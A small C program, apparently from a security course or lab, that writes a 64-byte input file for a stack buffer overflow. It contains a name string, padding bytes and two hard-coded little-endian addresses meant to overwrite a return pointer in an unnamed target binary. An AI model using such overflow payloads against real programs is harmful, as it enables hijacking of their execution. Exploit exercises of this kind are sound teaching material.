#include <stdio.h>
#include <stdlib.h>

int main(){
	int i;int buf[80];	
	FILE *f;
	f=fopen("data6","w");
	buf[0]='A';
	buf[1]='G';
	buf[2]='G';
	buf[3]='E';
	buf[4]='L';
	buf[5]='O';
	buf[6]='S';
	buf[7]='S';
	buf[8]='A';
	buf[9]='L';
	buf[10]='L';
	buf[11]='O';
	buf[12]='U';
	buf[13]='F';
	buf[14]='I';
	buf[15]='\0';
	for(i=16;i<56;i++)buf[i]='A';
        buf[i]=0x8e;i++;
        buf[i]=0x9e;i++;
        buf[i]=0x04;i++;
        buf[i]=0x08;i++;
        buf[i]=0xe0;i++;
        buf[i]=0x42;i++;
        buf[i]=0x0e;i++;
        buf[i]=0x08;
	for(i=0;i<64;i++)fputc(buf[i],f);
	fclose(f);
	return 0;
}
